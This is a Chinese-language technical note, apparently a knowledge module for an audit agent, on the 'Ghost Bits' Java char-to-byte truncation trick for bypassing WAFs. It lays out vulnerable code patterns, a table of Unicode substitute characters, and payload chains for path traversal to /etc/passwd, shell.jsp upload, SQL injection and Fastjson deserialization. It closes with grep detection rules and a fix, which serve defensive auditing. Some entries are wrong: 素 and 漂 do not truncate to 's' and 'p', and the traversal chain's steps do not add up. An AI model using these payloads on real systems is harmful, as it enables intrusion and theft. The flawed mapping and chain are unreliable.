# Ghost Bits (幽灵比特位) — Java WAF Bypass Technique

## Core Principle

Java `char` 是 16 位 (UTF-16 code unit)，`byte` 是 8 位。当调用 `OutputStream.write(int b)` 时，Java 文档明确写有：**"The 24 high-order bits of b are ignored"** — 高 24 位被静默丢弃，只取低 8 位写入底层流。

攻击者挑选**低 8 位恰好等于危险 ASCII 字符**的 Unicode 字符构造 payload：

```
WAF 视角:  harmless Unicode characters (no dangerous pattern)
  ↓ baos.write(ch) 截断高8位
App 视角:  ../../etc/passwd or ' OR 1=1 -- or shell.jsp
```

这是 2026 年 Black Hat Asia 上披露的架构级缺陷，也称 **Cast Attack**。不是单个 CVE，而是一整类缺陷。

---

## 危险代码模式

### 模式 1: `OutputStream.write(ch)` — 核心触发点

```java
// Spring 的 uriDecode 简化逻辑（CVE-2025-41242 根源）
ByteArrayOutputStream baos = new ByteArrayOutputStream(length);
for (int i = 0; i < length; i++) {
    int ch = source.charAt(i);  // ch 是完整 16-bit Unicode 值
    baos.write(ch);  // ← VULN: 只写低 8 位，高 8 位丢弃
}
// baos 中的字节流 → 被后续代码当作路径/文件名
```

### 模式 2: `(byte) ch` 强制窄化转换

```java
// 窄化转换 → 高 8 位直接丢弃
String input = request.getParameter("path");
for (int i = 0; i < input.length(); i++) {
    byte b = (byte) input.charAt(i);  // ← VULN: Unicode '阮' 0x962E → byte 0x2E = '.'
    builder.append((char) b);
}
```

### 模式 3: `ch & 0xFF` / `ch & 255`

```java
// 位运算截断 → 同效果
byte decoded = (byte) (ch & 0xFF);
```

### 模式 4: `DataOutputStream.writeBytes(String)`

```java
// 文档明确：逐个字符截断高 8 位写入
DataOutputStream dos = new DataOutputStream(socket.getOutputStream());
dos.writeBytes(userInput);  // ← VULN
```

### 模式 5: 宽松解码

```java
// 容错解码：非法 %xx 字符不抛出异常，取原始 char 值
// 配合 %u002e 等 Unicode escape 被 Jetty/Tomcat 解码
```

---

## 攻击字符映射表

| 目标 ASCII | Hex | Ghost Char | Unicode | 应用场景 |
|-----------|-----|-----------|---------|---------|
| `.` | 0x2E | 阮 | U+962E | 路径穿越 `../`，文件后缀 `.jsp` |
| `/` | 0x2F | 伯 | U+4F2F | 路径分隔符 |
| `%` | 0x25 | 严 | U+4E25 | URL 编码 `%xx` |
| `0` | 0x30 | 丰 | U+4E30 | 数字 |
| `2` | 0x32 | 甲 | U+7532 | 数字 |
| `e` | 0x65 | 来 | U+6765 | 字母，`e` 在 `etc`、`exec` 中 |
| `u` | 0x75 | 灵 | U+7075 | 字母，`u` 在 `upload`、URL 中 |
| `j` | 0x6A | 陪 | U+966A | 字母，`j` 在 `.jsp`、`jndi` 中 |
| `s` | 0x73 | 素 | U+7D20 | 字母，`s` 在 `select`、`jsp` 中 |
| `p` | 0x70 | 漂 | U+6F02 | 字母，`p` 在 `.jsp`、`passwd` 中 |
| `\r` | 0x0D | 瘍 | U+760D | CRLF 注入 |
| `\n` | 0x0A | 瘊 | U+760A | CRLF 注入 |
| `'` | 0x27 | 串 | U+4E32 | SQL 注入单引号 |
| ` ` | 0x20 | 丒 | U+4E12 | 空格 |

---

## 攻击链

### 路径穿越 (CVE-2025-41242)

```
Payload:  /阮严灵丰丰甲来/阮严灵丰丰甲来/阮严灵丰丰甲来/etc/passw%64
           ↓ baos.write(ch)
           /.%u002e/.../../../etc/passw%64
           ↓ Jetty/Tomcat decode
           ../../../../../etc/passwd ✅
```

### 文件上传绕过

```
Payload:  shell.陪素漂  (jsp by ghost byte)
           ↓ baos.write(ch)
           shell.jsp ✅
WAF sees:  三个汉字 → safe → allows upload
App stores: shell.jsp → RCE
```

### SQL 注入绕过

```
Payload:  admin串 OR 1=1 --
           ↓ (byte) ch
           admin' OR 1=1 -- ✅
WAF sees:  No single quote → passes SQL injection check
DB sees:   admin' OR 1=1 -- → returns all rows
```

### 反序列化绕过 (BCEL/Fastjson)

```
Payload for Fastjson type bypass:
  {"@type":"com.sun.org.apache.bcel.灵internal.util.ClassLoader"}
   ↓
  ClassLoader ✅
```

---

## 影响的组件 / CVE

| CVE/影响 | 组件 | 攻击目标 |
|-----------|------|---------|
| CVE-2025-41242 | Spring + Jetty | 路径穿越 |
| CVE-2023-32315 | Openfire | 路径穿越 bypass |
| CVE-2024-36401 | GeoServer | RCE bypass (CVSS 9.8) |
| CVE-2022-22965 | Spring4Shell | RCE bypass |
| — | Apache HttpClient ≤4.5.9 | HTTP 请求走私 |
| CVE-2026-21933 | JDK HttpServer | HTTP 请求走私 |

---

## 代码审计检测

### Grep 扫描

```bash
# 模式 1: write() 调用
grep -rn "\.write\(\s*\w+\.charAt\|baos\.write" --include="*.java" src/

# 模式 2: 窄化转换 (byte)
grep -rn "(byte)\s*\w+\.charAt\|(byte)\s*\w+\.codePointAt" --include="*.java" src/

# 模式 3: DataOutputStream
grep -rn "DataOutputStream\|writeBytes" --include="*.java" src/

# 模式 4: 位运算截断
grep -rn "&\s*0[xX]FF\|&\s*255" --include="*.java" src/
```

### 审计判定

- `baos.write(ch)` 后字节被用作路径/文件名 → ghost bit path traversal / upload bypass
- `(byte) ch` 后拼入 SQL/命令字符串 → ghost bit SQL/command injection
- `(byte) ch` 后传入 `Class.forName()` / 类加载器 → ghost bit deserialization bypass
- 有 `%xx` URL 解码 + `write()` 链 → CVE-2025-41242 模式

---

## 修复

```java
// ❌ 危险
baos.write(ch);

// ✅ 安全
byte[] bytes = String.valueOf((char) ch).getBytes(StandardCharsets.UTF_8);
baos.write(bytes);
```

---

## Ghost Bits 另一分支: Character.digit() / Fastjson @type 绕过

除 `baos.write()` 截断外，Ghost Bits 还有第二个攻击面：**Java 标准库字符分类函数**把非预期 Unicode 字符识别为 hex digit。详见 [knowledge/deserialization.md](deserialization.md) 的 "Ghost Bits @type Bypass" 章节。

核心机制：
- Fastjson `\x` escape: `digits[]` 数组对非 hex 字符返回 0 → `\x4_` = `@`，WAF 不识别 `\x4_type` 为 `@type`
- Fastjson `\u` escape: `Character.digit(c, 16)` 在全 Unicode 范围接受远超 0-9a-fA-F 的字符 → 替换 hex digit 为等价字符绕过 WAF

## 与现有 knowledge 模块的交叉

加载 Ghost Bits 当：
1. 审计中遇到 WAF/filter 拦截了 payload，但确定漏洞存在
2. 代码 grep 命中了上述 4 种危险模式
3. 文件上传/路径穿越/反序列化被后缀白名单或关键字黑名单阻挡
4. 项目使用 Spring + Jetty 且 CVE-2025-41242 未修复
5. Fastjson 1.x + parseObject 无具体 class → 检查 `\x` / `\u` @type 绕过
